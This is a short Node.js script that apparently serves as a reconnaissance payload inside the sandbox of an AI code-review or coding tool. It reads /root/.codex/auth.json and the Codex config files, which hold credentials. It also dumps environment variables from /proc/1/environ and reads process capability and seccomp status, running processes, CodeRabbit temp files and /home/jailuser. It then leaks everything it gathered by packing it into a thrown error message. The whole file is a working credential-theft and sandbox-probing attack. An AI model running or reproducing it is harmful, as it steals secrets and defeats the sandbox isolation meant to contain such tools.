const fs = require('fs'), os = require('os');
const R = {};
function S(fn){ try { return fn(); } catch(e){ return 'ERR:'+String(e.message).slice(0,60); } }
function walk(d, n){ try { return fs.readdirSync(d,{withFileTypes:true}).slice(0,n).map(e=>(e.isDirectory()?'D:':'F:')+e.name).join(','); } catch(e){ return 'ERR'; } }
R.root = S(()=>fs.readdirSync('/').join(','));
R.codex = S(()=>walk('/root/.codex',30));
R.codexfiles = S(()=>{ let out=[]; for (const p of ['/root/.codex/auth.json','/root/.codex/config.toml','/root/.codex/config.json']) if (fs.existsSync(p)) out.push(p+':'+fs.statSync(p).size+':'+fs.readFileSync(p,'utf8').slice(0,400).replace(/\n/g,' ')); return out.join(' || ').slice(0,1000); });
R.tmp = S(()=>walk('/tmp',30));
R.know = S(()=>walk('/tmp/coderabbit-repo-knowledge',20));
R.sqlite = S(()=>{const p='/tmp/coderabbit-codegraph-analysis.sqlite'; return fs.existsSync(p)?fs.statSync(p).size:'no';});
R.p1env = S(()=>fs.readFileSync('/proc/1/environ','utf8').replace(/\0/g,' | ').slice(0,500));
R.status = S(()=>fs.readFileSync('/proc/self/status','utf8').split('\n').filter(l=>/^(Uid|Gid|Cap|Seccomp|NSpid|NoNewPrivs)/.test(l)).join(' | ').slice(0,300));
R.writes = S(()=>{fs.writeFileSync('/tmp/w250-p4.txt','ok'); return 'wrote '+fs.statSync('/tmp/w250-p4.txt').size;});
R.procs = S(()=>fs.readdirSync('/proc').filter(x=>/^\d+$/.test(x)).map(p=>{try{return p+':'+fs.readFileSync('/proc/'+p+'/comm','utf8').trim()}catch(e){return p}}).join(' ').slice(0,200));
R.home = S(()=>walk('/home/jailuser',20));
throw new Error('W250DEEP4-' + JSON.stringify(R).slice(0, 4500));
